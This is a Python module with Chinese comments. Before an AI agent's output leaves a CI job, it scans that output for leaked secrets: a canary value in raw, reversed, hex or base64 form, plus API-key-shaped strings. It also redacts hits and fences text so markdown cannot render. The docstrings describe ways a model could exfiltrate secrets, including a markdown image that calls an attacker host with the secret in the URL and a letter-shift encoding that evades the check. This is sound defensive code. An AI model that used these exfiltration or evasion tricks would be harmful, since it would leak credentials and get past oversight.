"""leak：在任何东西离开 job（artifact、PR 描述、评论）之前，查里面有没有密钥。三个脚本共用。

查两类：
1. 已知的秘密值（本课是 canary）：原文、倒序、去掉分隔符、hex、base64；
2. 长得像密钥的字符串：sk-ant-…、ghp_… / ghs_…、github_pat_…。

它是最后一道网，不是墙：换一种没列出来的编码（比如每个字母加一）就查不出来。
"""
from __future__ import annotations

import base64
import re
import textwrap

DUMMY_KEY = "sk-ant-dummy-not-a-real-key"      # Agent container 里的假 key，出现了也不算泄漏
KEY_SHAPES = re.compile(r"sk-ant-[A-Za-z0-9_-]{16,}|gh[pousr]_[A-Za-z0-9_.-]{20,}|github_pat_[A-Za-z0-9_]{20,}")
_SEP = re.compile(r"[\W_]+")


def _b64_cores(secret: str) -> list[str]:
    """secret 前面垫 0/1/2 个字节再编码，去掉受邻居影响的头尾——这样嵌在一大段文字里一起编码也能认出来。"""
    raw, out = secret.encode(), []
    for pad in range(3):
        enc = base64.b64encode(b"\0" * pad + raw).decode().rstrip("=")
        start = (pad * 8 + 5) // 6
        out.append(enc[start:len(enc) - 1])
    return out


def find_leaks(text: str, secrets: list[str]) -> list[str]:
    """返回命中的形式名（不返回秘密本身）；没有命中返回空列表。"""
    hits: set[str] = set()
    squeezed = _SEP.sub("", text).lower()
    joined = re.sub(r"\s+", "", text)
    for s in filter(None, secrets):
        if s in text:
            hits.add("原文")
        elif _SEP.sub("", s).lower() in squeezed:
            hits.add("拆开或改了分隔符")
        if s[::-1] in text:
            hits.add("倒序")
        if s.encode().hex() in joined.lower():
            hits.add("hex")
        if any(c in joined or c.replace("+", "-").replace("/", "_") in joined for c in _b64_cores(s)):
            hits.add("base64")
    if any(m != DUMMY_KEY for m in KEY_SHAPES.findall(text)):
        hits.add("像密钥的字符串")
    return sorted(hits)


def redact(text: str, secrets: list[str]) -> str:
    """给日志和记录用：把原文和像密钥的字符串抹掉。"""
    for s in filter(None, secrets):
        text = text.replace(s, "<canary>")
    return KEY_SHAPES.sub(lambda m: m.group() if m.group() == DUMMY_KEY else "<像密钥的字符串>", text)


def strings(obj) -> list[str]:
    """JSON 结构里所有的字符串（包括键）。要查的是模型真正写的字，不是 json.dumps 之后的：
    那里换行变成了反斜杠加 n，把秘密用换行拆开就查不出来了。"""
    if isinstance(obj, str):
        return [obj]
    if isinstance(obj, dict):
        return [s for k, v in obj.items() for s in strings(k) + strings(v)]
    if isinstance(obj, (list, tuple)):
        return [s for v in obj for s in strings(v)]
    return []


REMOVED = "<命中泄漏检查，已移除>"


def scrub(obj, secrets: list[str]):
    """记录离开 job 之前：原文抹掉；抹完还命中（编码过、拆开写）的，整个字段移除。"""
    if isinstance(obj, str):
        text = redact(obj, secrets)
        return REMOVED if find_leaks(text, secrets) else text
    if isinstance(obj, dict):
        return {scrub(k, secrets): scrub(v, secrets) for k, v in obj.items()}
    if isinstance(obj, (list, tuple)):
        return [scrub(v, secrets) for v in obj]
    return obj


def fence(text: str, limit: int = 2000) -> str:
    """模型写的文字要发到公开页面之前：整段放进代码块，原样显示、什么都不渲染。

    图片尤其不能渲染：![](https://攻击者/?d=秘密) 一显示，就有一次对外请求。Markdown 的写法太多
    （引用式图片、HTML 实体……），逐个删总有漏；放进代码块，链接、图片、@某人、Closes #5 就都不起作用。
    围栏要比内容里最长的一串反引号更长，否则内容可以提前把代码块关掉。
    """
    text = "".join(c for c in text.replace("\r", "\n") if c.isprintable() or c == "\n")
    if len(text) > limit:
        text = text[:limit] + "…（已截断）"
    lines = [w for line in text.split("\n") for w in (textwrap.wrap(line, 60) or [""])]
    ticks = "`" * max(3, 1 + max((len(m) for m in re.findall(r"`+", text)), default=0))
    return f"{ticks}text\n" + "\n".join(lines) + f"\n{ticks}"
